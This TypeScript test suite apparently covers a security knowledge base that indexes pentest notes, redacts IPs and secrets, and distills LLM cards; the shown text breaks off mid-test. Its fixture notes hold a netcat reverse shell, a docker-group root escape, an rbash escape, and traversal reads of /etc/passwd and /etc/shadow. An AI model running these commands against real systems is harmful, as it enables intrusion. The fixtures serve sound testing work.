// core.test.ts — single focused, $0-offline suite (stub embedder + heuristic + :memory:/tmp sqlite).
import { test, expect, beforeAll, afterAll } from "bun:test";
import { mkdtempSync, mkdirSync, writeFileSync, rmSync, readFileSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { cleanMarkdown, redact, processDoc, scanVault, slugify, normalizeTag, type Config } from "../src/clean.ts";
import { openDb, syncVault, search, deleteDoc, exportPublicDb, stats, ftsQuery, getCard, expandCjkBigrams, writeCardsTree, type Embedder } from "../src/db.ts";
import { computeMetrics } from "../src/eval.ts";
import { distillDoc } from "../src/distill.ts";
import { startServer } from "../src/server.ts";

// ---- deterministic stub embedder ($0) ----
let embedCalls = 0;
const stub: Embedder = async (texts) => {
  embedCalls += texts.length;
  return texts.map((t) => {
    const v = new Array(1024).fill(0);
    for (let i = 0; i < t.length; i++) v[t.charCodeAt(i) % 1024] += 1;
    return v;
  });
};

let root: string, config: Config;

function writeVault(dir: string) {
  mkdirSync(join(dir, "Public"), { recursive: true });
  writeFileSync(join(dir, "Peppo default login && rbash escape && docker pe.md"), [
    "#foothold/postgre #privesc/linux", "## Recon",
    "```", "nmap -sCV 192.168.1.50",
    "Nmap scan report for 192.168.1.50", "PORT   STATE SERVICE VERSION",
    "113/tcp open  ident", "10000/tcp open http MiniServ 1.890",
    "| ssh-hostkey: 2048 aa:bb:cc:dd", "| ssl-cert: Subject: commonName=lab",
    "<html><body>big dump</body></html>", "_http-title: Login", "line a", "line b", "line c",
    "line d", "line e", "line f", "line g", "line h", "line i", "```",
    "## Privesc", "rbash with no vi, escape via ed. User in docker group.",
    "```bash", "# this is a comment #notag", "ed", "!'/bin/sh'",
    "docker run -v /:/mnt --rm -it redmine chroot /mnt bash", "```",
    "Reverse shell: nc 192.168.1.9 4444 -e /bin/bash",
  ].join("\n"));
  writeFileSync(join(dir, "Meathead.md"), "");
  writeFileSync(join(dir, "Chatty.md"), [
    "# Chatty", "```", "nmap -sCV 192.168.1.20",
    "Nmap scan report for 192.168.1.20", "PORT   STATE SERVICE VERSION",
    "22/tcp open ssh OpenSSH 8.2p1", "80/tcp open http Apache httpd 2.4.41",
    "443/tcp open https Apache httpd 2.4.41", "| ssh-hostkey: 2048 aa", "_http-title: Chatty", "```",
  ].join("\n"));
  writeFileSync(join(dir, "Bunyip need check answer.md"),
    "# Bunyip\nNotes here that are long enough to pass the eighty character meaningful-text gate easily.\n```\ncurl http://x/exploit\n```");
  writeFileSync(join(dir, "Public", "Apex filemanager 9.13.4 && crack bcrypt.md"), [
    "---", "seckb_visibility: public", "---", "# Apex",
    "Responsive FileManager 9.13.4 directory traversal reads config via PHPSESSID.",
    "```", "python 49359.py", "curl 'http://target/filemanager?path=/etc/passwd'", "```",
  ].join("\n"));
}

beforeAll(() => {
  root = mkdtempSync(join(tmpdir(), "seckb-"));
  config = {
    vaultDir: join(root, "vault"), dataDir: join(root, "data"),
    textbookSubdirs: ["Books"], publicSubdirs: ["Public"],
    ignoreDirs: [".obsidian", ".trash", ".git", "Templates", "Attachments", "Daily"],
    embedding: { baseUrl: "x", model: "x", dimensions: 1024 },
    llm: { baseUrl: "x", model: "x" },
    publish: { publicDbPath: join(root, "data", "public-kb.sqlite"), publicCardsDir: join(root, "data", "public-cards") }, tagAliases: { postgre: "service/postgresql" },
  };
  mkdirSync(config.dataDir, { recursive: true });
  writeVault(config.vaultDir);
});
afterAll(() => rmSync(root, { recursive: true, force: true }));

// ---- 1. audit: skip / draft / active ----
test("quality gate: skip empty, draft scan-only + need-check, active real writeup", () => {
  const docs = scanVault(config);
  const byName = (s: string) => docs.find((d) => d.relPath.includes(s))!;
  expect(byName("Meathead").status).toBe("skipped");
  expect(byName("Chatty").status).toBe("draft");
  expect(byName("Bunyip").status).toBe("draft");
  expect(byName("Peppo").status).toBe("active");
  expect(byName("Apex").status).toBe("active");
  expect(byName("Apex").visibility).toBe("public");
  expect(byName("Peppo").visibility).toBe("personal");
  expect(byName("Peppo").chainHints.length).toBe(3);
});

// ---- 2. log folding ----
test("nmap log folding keeps ports/command, drops hostkey/ssl/html", () => {
  const nmap = ["```", "nmap -sV 192.168.1.1", "PORT STATE SERVICE", "22/tcp open ssh",
    "| ssh-hostkey: aa", "| ssl-cert: cc", "<html>junk</html>", "_http-title: X",
    "a", "b", "c", "d", "e", "f", "g", "h", "i", "```"].join("\n");
  const { cleaned } = cleanMarkdown(nmap, {});
  expect(cleaned).toContain("nmap -sV");
  expect(cleaned).toContain("22/tcp open ssh");
  expect(cleaned).toContain("_http-title");
  expect(cleaned).not.toContain("ssh-hostkey");
  expect(cleaned).not.toContain("ssl-cert");
  expect(cleaned).not.toContain("<html>");
});

// ---- 3. #tag extraction excludes code fences ----
test("tags extracted outside fences only; aliases normalized", () => {
  const md = "#foothold/smtp real tag\n```bash\n# just a bash comment\n#notatag\n```\n#postgre";
  const { tags } = cleanMarkdown(md, { postgre: "service/postgresql" });
  expect(tags).toContain("foothold/smtp");
  expect(tags).toContain("service/postgresql"); // aliased
  expect(tags).not.toContain("notatag");
  expect(tags).not.toContain("just");
});

// ---- 4. redaction ----
test("redact: attacker vs target IP, PEM key, API token", () => {
  const out = redact([
    "target is 192.168.1.50 and 10.10.10.5",
    "nc 192.168.1.9 4444 -e /bin/bash",
    "-----BEGIN RSA PRIVATE KEY-----\nabc\n-----END RSA PRIVATE KEY-----",
    "token sk-abcdef1234567890abcdefghij and AKIAIOSFODNN7EXAMPLE",
  ].join("\n"));
  expect(out).toContain("<TARGET_IP>");
  expect(out).toContain("<ATTACKER_IP>");
  expect(out).not.toMatch(/192\.168\.1\.\d/);
  expect(out).toContain("<REDACTED_PRIVATE_KEY>");
  expect(out).toContain("<REDACTED_SECRET>");
  expect(out).not.toContain("AKIAIOSFODNN7EXAMPLE");
});

// ---- 5. incremental sync + delete cascade ----
test("incremental sync skips unchanged, reprocesses changed, cascades deletes", async () => {
  const db = openDb(":memory:", config);
  const r1 = await syncVault(db, config, { embedder: stub, mode: "heuristic" });
  expect(r1.processed).toBe(5);
  const r2 = await syncVault(db, config, { embedder: stub, mode: "heuristic" });
  expect(r2.processed).toBe(0);
  expect(r2.skipped).toBe(5);

  const peppo = "Peppo default login && rbash escape && docker pe.md";
  const before = (db.query("SELECT COUNT(*) n FROM cards WHERE doc_path = ?").get(peppo) as any).n;
  expect(before).toBeGreaterThan(0);
  deleteDoc(db, peppo);
  expect((db.query("SELECT COUNT(*) n FROM cards WHERE doc_path = ?").get(peppo) as any).n).toBe(0);
  expect((db.query("SELECT COUNT(*) n FROM cards_fts WHERE id LIKE 'peppo%'").get() as any).n).toBe(0);
  expect((db.query("SELECT COUNT(*) n FROM cards_vec WHERE id LIKE 'peppo%'").get() as any).n).toBe(0);
  expect((db.query("SELECT COUNT(*) n FROM docs WHERE path = ?").get(peppo) as any).n).toBe(0);
  db.close();
});

// ---- 6. FTS5 special-char safety + hybrid search ----
test("FTS5 tolerates special chars; hybrid search returns relevant hits", async () => {
  const db = openDb(":memory:", config);
  await syncVault(db, config, { embedder: stub, mode: "heuristic" });
  expect(ftsQuery('curl -X POST "9.13.4 /etc/passwd')).toBe('"curl" OR "-X" OR "POST" OR "9.13.4" OR "/etc/passwd"');
  const q = "rbash no vi escape ed docker group";
  const vec = new Float32Array((await stub([q]))[0]);
  expect(() => search(db, 'curl -X POST ")(* 9.13.4', vec, {})).not.toThrow();
  const hits = search(db, q, vec, { topK: 5 });
  expect(hits.some((h) => h.docPath.includes("Peppo"))).toBe(true);
  expect(hits.some((h) => h.docPath.includes("Meathead") || h.docPath.includes("Chatty"))).toBe(false);
  const apex = search(db, "Responsive FileManager 9.13.4 traversal", new Float32Array((await stub(["x"]))[0]), {});
  expect(apex.some((h) => h.docPath.includes("Apex"))).toBe(true);
  db.close();
});

// ---- 7. query embed cache hit ----
test("query embed cache: identical queries embed once", async () => {
  const srv = startServer({ config, embedder: stub, readonly: false, dbPath: ":memory:", port: 0 });
  embedCalls = 0;
  const base = `http://127.0.0.1:${srv.port}/api/search`;
  const body = JSON.stringify({ query: "same query text", topK: 3 });
  const opt = { method: "POST", headers: { "content-type": "application/json" }, body };
  const a = await fetch(base, opt); expect(a.status).toBe(200);
  await fetch(base, opt);
  expect(embedCalls).toBe(1); // second call served from in-memory cache
  srv.stop(true);
});

// ---- 7b. UI + logo are served ----
test("GET / serves the AskCyber UI and GET /logo.png the logo", async () => {
  const srv = startServer({ config, embedder: stub, readonly: false, dbPath: ":memory:", port: 0 });
  const ui = await fetch(`http://127.0.0.1:${srv.port}/`);
  expect(ui.status).toBe(200);
  const html = await ui.text();
  expect(html).toContain("AskCyber is an ultra-minimal, open-source 3-domain security knowledge base");
  expect(html).toContain('src="/logo.png"');
  expect(html).toContain('href="https://github.com/flashoop/askcyber"');
  expect(html).not.toContain("Built in ~1,100 lines");
  expect(html).toContain('href="https://autored.ai"');
  expect(html).toContain('src="/autored.png"');
  expect(html).toContain("autored.ai</b> is an open-source automated red teaming platform");
  const logo = await fetch(`http://127.0.0.1:${srv.port}/logo.png`);
  expect(logo.status).toBe(200);
  expect(logo.headers.get("content-type")).toContain("image/png");
  expect(new Uint8Array(await logo.arrayBuffer()).slice(1, 4)).toEqual(new Uint8Array([0x50, 0x4e, 0x47])); // "PNG"
  const ar = await fetch(`http://127.0.0.1:${srv.port}/autored.png`);
  expect(ar.status).toBe(200);
  expect(ar.headers.get("content-type")).toContain("image/png");
  expect((await fetch(`http://127.0.0.1:${srv.port}/other.png`)).status).toBe(404); // only the two named logos are served
  srv.stop(true);
});

// ---- 8. READONLY rate limit ----
test("READONLY rate limit: 21st request in a window gets 429", async () => {
  const rlPath = join(config.dataDir, "rl.sqlite");
  openDb(rlPath, config).close(); // materialize a readable file with schema
  const srv = startServer({ config, embedder: stub, readonly: true, dbPath: rlPath, port: 0 });
  const base = `http://127.0.0.1:${srv.port}/api/search`;
  const opt = { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ query: "q" }) };
  let last = 200;
  for (let i = 0; i < 21; i++) last = (await fetch(base, opt)).status;
  expect(last).toBe(429);
  srv.stop(true);
});

// ---- 9. public export isolation ----
test("public export: only active+public, raw stripped, personal absent", async () => {
  const db = openDb(config.dataDir + "/kb.sqlite", config);
  await syncVault(db, config, { embedder: stub, mode: "heuristic" });
  exportPublicDb(db, config.publish.publicDbPath, config.embedding.dimensions);
  db.close();

  const pub = openDb(config.publish.publicDbPath, config, { readonly: true });
  expect((pub.query("SELECT COUNT(*) n FROM docs WHERE visibility != 'public'").get() as any).n).toBe(0);
  expect((pub.query("SELECT COUNT(*) n FROM docs WHERE status != 'active'").get() as any).n).toBe(0);
  expect((pub.query("SELECT COUNT(*) n FROM cards WHERE raw_excerpt != ''").get() as any).n).toBe(0);
  expect((pub.query("SELECT COUNT(*) n FROM cards WHERE body_json LIKE '%rawExcerpt%'").get() as any).n).toBe(0); // fix 4
  expect((pub.query("SELECT COUNT(*) n FROM cards WHERE doc_path LIKE '%Peppo%'").get() as any).n).toBe(0);
  expect((pub.query("SELECT COUNT(*) n FROM cards WHERE doc_path LIKE '%Apex%'").get() as any).n).toBeGreaterThan(0);
  const hit = search(pub, "filemanager 9.13.4 traversal", new Float32Array((await stub(["x"]))[0]), { onlyPublic: true });
  expect(hit.some((h) => h.docPath.includes("Apex"))).toBe(true);
  pub.close();
});

// ---- 10. eval math ----
test("computeMetrics: recall + MRR math", () => {
  const m = computeMetrics([
    { expect: "Peppo", hitPaths: ["x/Peppo.md", "a.md"] }, // rank 1
    { expect: "Apex", hitPaths: ["a.md", "b/Apex.md"] },   // rank 2
    { expect: "Clue", hitPaths: ["a", "b", "c", "Clue"] }, // rank 4
    { expect: "Gone", hitPaths: ["a", "b"] },              // miss
  ]);
  expect(m.recall1).toBe(0.25);
  expect(m.recall3).toBe(0.5);
  expect(m.recall5).toBe(0.75);
  expect(m.mrr).toBe(+((1 + 0.5 + 0.25) / 4).toFixed(3));
  expect(m.failed.length).toBe(2); // Clue (rank>3) + Gone (miss)
});

// ---- 11. fix 1: version numbers are not redacted as IPs ----
test("redact preserves software version numbers (10.1.48), redacts true IPs", () => {
  const out = redact("MySQL 5.5.5-10.1.48-MariaDB on host 192.168.1.50 open port 10.0");
  expect(out).toContain("10.1.48");  // version kept
  expect(out).toContain("5.5.5");
  expect(out).toContain("10.0");     // 2-octet is not an RFC1918 /8 address
  expect(out).toContain("<TARGET_IP>");
  expect(out).not.toContain("192.168.1.50");
});

// ---- 12. fix 2: nested tag-prefix normalization ----
test("tagAliases normalize nested prefixes and exact matches", () => {
  const aliases = { linux_priv_escaltion: "privesc/linux", postgre: "service/postgresql" };
  expect(normalizeTag("linux_priv_escaltion/docker", aliases)).toBe("privesc/linux/docker");
  expect(normalizeTag("linux_priv_escaltion/rbash", aliases)).toBe("privesc/linux/rbash");
  expect(normalizeTag("postgre", aliases)).toBe("service/postgresql"); // exact
  expect(normalizeTag("unrelated/tag", aliases)).toBe("unrelated/tag"); // untouched
  const { tags } = cleanMarkdown("#linux_priv_escaltion/docker here", aliases);
  expect(tags).toContain("privesc/linux/docker");
});

// ---- 13. fix 3: non-ASCII / long filenames yield distinct slugs + card ids ----
test("slugify disambiguates Chinese filenames; card ids stay distinct", async () => {
  const s1 = slugify("内网渗透.md");
  const s2 = slugify("Web安全.md");
  expect(s1).not.toBe(s2);
  expect(s1).not.toBe("doc");
  expect(s2).not.toBe("doc");

  const vdir = mkdtempSync(join(tmpdir(), "seckb-cn-"));
  writeFileSync(join(vdir, "内网渗透.md"), "# 内网渗透\nPivot via chisel and proxychains to reach the internal subnet host.\n```\nchisel client 1.1.1.1:8080 R:1080:socks\n```");
  writeFileSync(join(vdir, "Web安全.md"), "# Web安全\nSQL injection union select to dump the users table and crack hashes offline.\n```\nsqlmap -u http://x --dump\n```");
  const cfg: Config = { ...config, vaultDir: vdir, dataDir: join(vdir, "data") };
  mkdirSync(cfg.dataDir, { recursive: true });
  const db = openDb(":memory:", cfg);
  await syncVault(db, cfg, { embedder: stub, mode: "heuristic" });
  const slugs = (db.query("SELECT DISTINCT substr(id, 1, instr(id,'#')-1) s FROM cards").all() as { s: string }[]).map((r) => r.s);
  expect(new Set(slugs).size).toBe(slugs.length); // all card-id slug prefixes unique
  expect(slugs.length).toBeGreaterThanOrEqual(2);
  db.close();
  rmSync(vdir, { recursive: true, force: true });
});

// ---- 15. fix 6: malformed JSON on /api/search -> 400 ----
test("malformed JSON body returns 400 (not 500)", async () => {
  const srv = startServer({ config, embedder: stub, readonly: false, dbPath: ":memory:", port: 0 });
  const r = await fetch(`http://127.0.0.1:${srv.port}/api/search`, {
    method: "POST", headers: { "content-type": "application/json" }, body: "{ not valid json",
  });
  expect(r.status).toBe(400);
  srv.stop(true);
});

// ---- 16. fix 6: READONLY cannot fetch personal/draft cards by id ----
test("GET /api/cards/:id returns 404 for personal cards in readonly mode", async () => {
  const db = openDb(config.dataDir + "/kb16.sqlite", config);
  await syncVault(db, config, { embedder: stub, mode: "heuristic" });
  const personalId = (db.query("SELECT c.id FROM cards c JOIN docs d ON d.path = c.doc_path WHERE d.visibility = 'personal' LIMIT 1").get() as { id: string }).id;
  const publicId = (db.query("SELECT c.id FROM cards c JOIN docs d ON d.path = c.doc_path WHERE d.visibility = 'public' LIMIT 1").get() as { id: string }).id;
  db.close();

  const srv = startServer({ config, embedder: stub, readonly: true, dbPath: config.dataDir + "/kb16.sqlite", port: 0 });
  const get = async (id: string) => (await fetch(`http://127.0.0.1:${srv.port}/api/cards/${encodeURIComponent(id)}`)).status;
  expect(await get(personalId)).toBe(404); // personal never leaks by id
  expect(await get(publicId)).toBe(200);   // public still reachable
  srv.stop(true);
});

// ---- 17. CJK bigrams: Chinese sub-words hit via pure FTS5; display text stays clean ----
test("CJK bigrams: continuous Chinese substrings match in FTS5, display fields unexpanded", async () => {
  expect(expandCjkBigrams("通过软连接提权 rbash 9.13.4")).toBe("通过软连接提权 通过 过软 软连 连接 接提 提权 rbash 9.13.4");
  expect(expandCjkBigrams("ident-user-enum 113 curl -X POST")).toBe("ident-user-enum 113 curl -X POST"); // ASCII untouched
  expect(ftsQuery('curl -X POST "9.13.4 /etc/passwd')).toBe('"curl" OR "-X" OR "POST" OR "9.13.4" OR "/etc/passwd"');

  const vdir = mkdtempSync(join(tmpdir(), "seckb-cjk-"));
  writeFileSync(join(vdir, "Cassios 提权笔记.md"), [
    "# 通过软连接提权",
    "sudoedit 通过软连接提权读取 root 文件，先利用目录遍历读取配置拿到凭据。",
    "```", "sudoedit /var/www/../../etc/shadow", "curl -X POST http://target/api", "```",
  ].join("\n"));
  const cfg: Config = { ...config, vaultDir: vdir, dataDir: join(vdir, "data") };
  mkdirSync(cfg.dataDir, { recursive: true });
  const db = openDb(":memory:", cfg);
  await syncVault(db, cfg, { embedder: stub, mode: "heuristic" });
  for (const q of ["软连接", "目录遍历"]) {
    const hits = search(db, q, null); // queryVec = null -> FTS5 alone must find it
    expect(hits.length).toBeGreaterThan(0);
    expect(hits[0].docPath).toContain("Cassios");
    for (const h of hits) {
      expect(h.title).not.toContain("软连 连接");
      expect(h.summary).not.toContain("目录 录遍");
    }
  }
  expect(search(db, 'curl -X POST "9.13.4 /etc/passwd', null)[0]?.docPath).toContain("Cassios"); // ASCII path intact
  db.close();
  rmSync(vdir, { recursive: true, force: true });
});

// ---- 18. LLM distill over OpenCode Go's Anthropic Messages route (local mock, $0) ----
test("LLM distill: Messages request shape + headers, tolerant JSON parse, refusal -> heuristic", async () => {
  const seen: { path: string; headers: Record<string, string>; body: any }[] = [];
  let refuse = false;
  const mock = Bun.serve({
    port: 0, hostname: "127.0.0.1",
    async fetch(req) {
      seen.push({ path: new URL(req.url).pathname, headers: Object.fromEntries(req.headers), body: await req.json() });
      if (refuse) return Response.json({ type: "message", content: [], stop_reason: "refusal" });
      const reply = { cards: [{ phase: "privesc", title: "rbash escape via ed", triggers: ["rbash"], ports: [22], services: ["ssh"], tags: [],
        summary: "Escape rbash with ed, then abuse docker group membership to mount the host root.", commands: ["ed", "!'/bin/sh'"], rawExcerpt: "ed" }] };
      return Response.json({ type: "message", stop_reason: "end_turn",
        content: [{ type: "thinking", thinking: "" }, { type: "text", text: "```json\n" + JSON.stringify(reply) + "\n```" }] });
    },
  });
  const prevKey = process.env.SECKB_LLM_API_KEY;
  process.env.SECKB_LLM_API_KEY = "test-key";
  try {
    const cfg: Config = { ...config, llm: { baseUrl: `http://127.0.0.1:${mock.port}/inference/go/anthropic`, model: "deepseek-v4.1-flash" } };
    const doc = scanVault(cfg).find((d) => d.relPath.includes("Peppo"))!;
    const cards = await distillDoc(doc, cfg, "llm");
    expect(cards.map((c) => c.title)).toEqual(["rbash escape via ed"]); // fenced JSON after a thinking block still parses

    const r = seen[0];
    expect(r.path).toBe("/inference/go/anthropic/v1/messages");
    expect(r.headers.authorization).toBe("Bearer test-key");
    expect(r.headers["user-agent"]).toBe("seckb/0.1");
    expect(r.headers["x-opencode-session"]).toMatch(/^seckb-[0-9a-f]{16}$/);
    expect(r.body.model).toBe("deepseek-v4.1-flash");
    expect(r.body.max_tokens).toBeGreaterThan(0);
    expect(typeof r.body.system).toBe("string");
    expect(r.body.temperature).toBeUndefined();
    expect(r.body.response_format).toBeUndefined();
    expect(r.body.messages).toHaveLength(1);
    expect(r.body.messages[0].content).not.toMatch(/192\.168\.\d+\.\d+/); // redacted before egress

    refuse = true;
    const fallback = await distillDoc(doc, cfg, "llm"); // refused twice -> heuristic cards, never zero
    expect(fallback.length).toBeGreaterThan(0);
    expect(seen).toHaveLength(3);
    expect(seen[1].headers["x-opencode-session"]).toBe(seen[2].headers["x-opencode-session"]); // stable across the retry
  } finally {
    if (prevKey === undefined) delete process.env.SECKB_LLM_API_KEY; else process.env.SECKB_LLM_API_KEY = prevKey;
    mock.stop(true);
  }
});

// ---- 19-23. Phase 2: three domains (redteam / blueteam / compliance) ----
function writeDomainVault(dir: string) {
  for (const d of ["Public/redteam", "Public/blueteam", "Public/compliance", "Private"]) mkdirSync(join(dir, d), { recursive: true });
  writeFileSync(join(dir, "Public/redteam/Apex filemanager traversal.md"), "# Apex\nResponsive FileManager 9.13.4 directory traversal reads the config, then reuse the creds over ssh.\n```\ncurl 'http://<TARGET_IP>/filemanager?path=../../etc/passwd'\nssh <USER>@<TARGET_IP>\n```");
  writeFileSync(join(dir, "Public/blueteam/ssh hardening.md"), "# SSH hardening and detection\nDisable ssh password login, then detect brute force in auth.log and alert on bursts.\n```\nsudo sshd -T | grep passwordauthentication\nsudo grep 'Failed password' /var/log/auth.log\n```");
  writeFileSync(join(dir, "Public/compliance/logging evidence.md"), "# Logging control evidence\nISO 27001 A.8.15 logging control: collect audit evidence that ssh auth events reach the central store.\n```\nsudo auditctl -s\nsudo journalctl -u ssh --since -1h\n```");
  writeFileSync(join(dir, "Public/redteam/misfiled.md"), "---\nseckb_domain: blueteam\n---\n# Sysmon detection\nDetect ssh tunnel processes with a sysmon rule and alert the SOC; frontmatter beats the folder.\n```\nsudo grep -i 'ssh -R' /var/log/syslog\n```");
  writeFileSync(join(dir, "Private/client notes.md"), "# Client ssh notes\nInternal engagement notes about ssh keys and hosts that must never be exported to the public db.\n```\nssh -i id_rsa <USER>@<TARGET_IP>\n```");
  writeFileSync(join(dir, "README.md"), "# Knowledge base\nThis readme explains the folder layout and is long enough to pass the eighty char gate otherwise.");
  writeFileSync(join(dir, "Public/README.md"), "# Public\nEverything below this folder is published to the read-only public search for everyone to see.");
}

function domainConfig(tag: string): Config {
  const root = mkdtempSync(join(tmpdir(), `seckb-${tag}-`));
  const cfg: Config = { ...config, vaultDir: join(root, "kb"), dataDir: join(root, "data"), publish: { publicDbPath: join(root, "data", "public-kb.sqlite"), publicCardsDir: join(root, "data", "public-cards") } };
  mkdirSync(cfg.dataDir, { recursive: true });
  writeDomainVault(cfg.vaultDir);
  return cfg;
}

test("domain detection: frontmatter > path segment > default redteam; README.md skipped", () => {
  const body = "# T\nEnough meaningful text here to clear the eighty character quality gate for a note.\n```\nsudo id\n```";
  const dom = (rel: string, raw = body) => processDoc("/x/" + rel, rel, raw, config).domain;
  expect(dom("Public/blueteam/a.md")).toBe("blueteam");
  expect(dom("compliance/b.md")).toBe("compliance");
  expect(dom("Public/redteam/c.md")).toBe("redteam");
  expect(dom("loose-note.md")).toBe("redteam");                 // default
  expect(dom("Public/notblueteam/d.md")).toBe("redteam");       // segment match only
  expect(dom("Public/redteam/e.md", "---\nseckb_domain: compliance\n---\n" + body)).toBe("compliance");
  expect(dom("Public/blueteam/f.md", "---\nseckb_domain: purple\n---\n" + body)).toBe("blueteam"); // invalid value -> path

  const cfg = domainConfig("detect");
  const docs = scanVault(cfg);
  expect(docs.some((d) => /README\.md$/.test(d.relPath))).toBe(false);
  expect(docs.find((d) => d.relPath.includes("misfiled"))!.domain).toBe("blueteam");
  expect(docs.find((d) => d.relPath.startsWith("Private/"))!.visibility).toBe("personal");
  rmSync(join(cfg.vaultDir, ".."), { recursive: true, force: true });
});

test("search() + stats(): domain filter, per-domain phases, domains counts", async () => {
  const cfg = domainConfig("search");
  const db = openDb(":memory:", cfg);
  await syncVault(db, cfg, { embedder: stub, mode: "heuristic" });
  const q = "ssh password auth log detection";
  const vec = new Float32Array((await stub([q]))[0]);
  const all = search(db, q, vec, { topK: 15 });
  expect(new Set(all.map((h) => h.domain)).size).toBeGreaterThanOrEqual(2);
  for (const d of ["redteam", "blueteam", "compliance"] as const) {
    const hits = search(db, q, vec, { topK: 15, domain: d });
    expect(hits.length).toBeGreaterThan(0);
    expect(hits.every((h) => h.domain === d)).toBe(true);
  }
  const phases = (d: string) => (db.query("SELECT DISTINCT phase FROM cards WHERE domain = ?").all(d) as { phase: string }[]).map((r) => r.phase);
  for (const p of phases("blueteam")) expect(["hardening", "detection", "response", "concept"]).toContain(p);
  for (const p of phases("compliance")) expect(["control", "audit_evidence", "concept"]).toContain(p);

  const s = stats(db, false);
  const count = (d: string) => (db.query("SELECT COUNT(*) n FROM cards WHERE domain = ?").get(d) as any).n;
  expect(s.domains).toEqual({ redteam: count("redteam"), blueteam: count("blueteam"), compliance: count("compliance") });
  expect(s.domains.blueteam).toBeGreaterThan(0);
  expect(s.domains.compliance).toBeGreaterThan(0);
  expect(s.domains.redteam + s.domains.blueteam + s.domains.compliance).toBe(s.cards);
  db.close();
  rmSync(join(cfg.vaultDir, ".."), { recursive: true, force: true });
});

test("POST /api/search: domain filter, domain per hit, invalid domain -> 400", async () => {
  const cfg = domainConfig("api");
  const dbPath = join(cfg.dataDir, "kb.sqlite");
  const db = openDb(dbPath, cfg);
  await syncVault(db, cfg, { embedder: stub, mode: "heuristic" });
  db.close();
  const srv = startServer({ config: cfg, embedder: stub, readonly: false, dbPath, port: 0 });
  const post = (body: object) => fetch(`http://127.0.0.1:${srv.port}/api/search`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
  const r = await post({ query: "ssh logging evidence audit", domain: "compliance", topK: 10 });
  expect(r.status).toBe(200);
  const j = (await r.json()) as any;
  expect(j.domain).toBe("compliance");
  expect(j.count).toBeGreaterThan(0);
  expect(j.results.every((h: any) => h.domain === "compliance")).toBe(true);
  const mixed = (await (await post({ query: "ssh", topK: 15 })).json()) as any;
  expect(mixed.results.every((h: any) => ["redteam", "blueteam", "compliance"].includes(h.domain))).toBe(true);
  expect((await post({ query: "ssh", domain: "purpleteam" })).status).toBe(400);
  const st = (await (await fetch(`http://127.0.0.1:${srv.port}/api/stats`)).json()) as any;
  expect(Object.keys(st.domains).sort()).toEqual(["blueteam", "compliance", "redteam"]);
  srv.stop(true);
  rmSync(join(cfg.vaultDir, ".."), { recursive: true, force: true });
});

test("exportPublicDb keeps domain, excludes kb/Private/; migration + domain-change resync", async () => {
  const cfg = domainConfig("export");
  const dbPath = join(cfg.dataDir, "kb.sqlite");
  const db = openDb(dbPath, cfg);
  await syncVault(db, cfg, { embedder: stub, mode: "heuristic" });
  exportPublicDb(db, cfg.publish.publicDbPath, cfg.embedding.dimensions);

  const pub = openDb(cfg.publish.publicDbPath, cfg, { readonly: true });
  expect((pub.query("SELECT COUNT(*) n FROM docs WHERE path LIKE 'Private/%'").get() as any).n).toBe(0);
  expect((pub.query("SELECT COUNT(*) n FROM cards WHERE doc_path LIKE 'Private/%' OR search_text LIKE '%client notes%'").get() as any).n).toBe(0);
  const pubDomains = (pub.query("SELECT DISTINCT domain FROM docs ORDER BY domain").all() as { domain: string }[]).map((r) => r.domain);
  expect(pubDomains).toEqual(["blueteam", "compliance", "redteam"]);
  expect((pub.query("SELECT COUNT(*) n FROM cards c JOIN docs d ON d.path = c.doc_path WHERE c.domain != d.domain").get() as any).n).toBe(0);
  expect((pub.query("SELECT domain FROM docs WHERE path LIKE '%misfiled%'").get() as any).domain).toBe("blueteam");
  const ps = stats(pub, true);
  const mainPublic = (d: string) => (db.query("SELECT COUNT(*) n FROM cards WHERE domain = ? AND visibility = 'public'").get(d) as any).n;
  expect(ps.domains).toEqual({ redteam: mainPublic("redteam"), blueteam: mainPublic("blueteam"), compliance: mainPublic("compliance") });
  const hit = search(pub, "sshd password", new Float32Array((await stub(["sshd password"]))[0]), { onlyPublic: true, domain: "blueteam" });
  expect(hit.length).toBeGreaterThan(0);
  expect(hit.every((h) => h.domain === "blueteam" && !h.docPath.startsWith("Private/"))).toBe(true);
  pub.close();

  // a doc whose stored domain disagrees with the vault is re-distilled on the next incremental sync
  db.run("UPDATE docs SET domain = 'redteam' WHERE path LIKE '%ssh hardening%'");
  const r = await syncVault(db, cfg, { embedder: stub, mode: "heuristic" });
  expect(r.processed).toBe(1);
  expect((db.query("SELECT domain FROM docs WHERE path LIKE '%ssh hardening%'").get() as any).domain).toBe("blueteam");
  db.close();

  // pre-domain DB: openDb adds the column in place, existing rows default to redteam
  const old = join(cfg.dataDir, "old.sqlite");
  const raw = new (await import("bun:sqlite")).Database(old, { create: true });
  raw.run("CREATE TABLE docs (path TEXT PRIMARY KEY, sha256 TEXT NOT NULL, visibility TEXT NOT NULL, status TEXT NOT NULL, score INTEGER NOT NULL, broken_media INTEGER NOT NULL DEFAULT 0, updated_at INTEGER NOT NULL)");
  raw.run("CREATE TABLE cards (id TEXT PRIMARY KEY, doc_path TEXT NOT NULL REFERENCES docs(path) ON DELETE CASCADE, visibility TEXT NOT NULL, phase TEXT NOT NULL, title TEXT NOT NULL, summary TEXT NOT NULL, body_json TEXT NOT NULL, raw_excerpt TEXT NOT NULL DEFAULT '', search_text TEXT NOT NULL, score INTEGER NOT NULL)");
  raw.run("INSERT INTO docs VALUES ('old.md','x','personal','active',50,0,0)");
  raw.close();
  const mig = openDb(old, cfg);
  for (const t of ["docs", "cards"]) expect((mig.query(`PRAGMA table_info(${t})`).all() as { name: string }[]).some((c) => c.name === "domain")).toBe(true);
  expect((mig.query("SELECT domain FROM docs WHERE path = 'old.md'").get() as any).domain).toBe("redteam");
  expect(() => mig.run("UPDATE docs SET domain = 'purple' WHERE path = 'old.md'")).toThrow(); // CHECK constraint
  mig.close();
  rmSync(join(cfg.vaultDir, ".."), { recursive: true, force: true });
});

test("LLM distill: domain prompt + agent-ready rules; redact() runs over model output", async () => {
  const seen: any[] = [];
  const mock = Bun.serve({
    port: 0, hostname: "127.0.0.1",
    async fetch(req) {
      seen.push(await req.json());
      const card = { phase: "privesc", title: "Block 192.168.5.5 at the edge firewall", triggers: ["burst from 172.16.0.4"], ports: [22], services: ["ssh"], tags: [],
        summary: "Query the SIEM with key sk-abcdefghijklmnopqrstuvwx to list ssh brute-force alerts.",
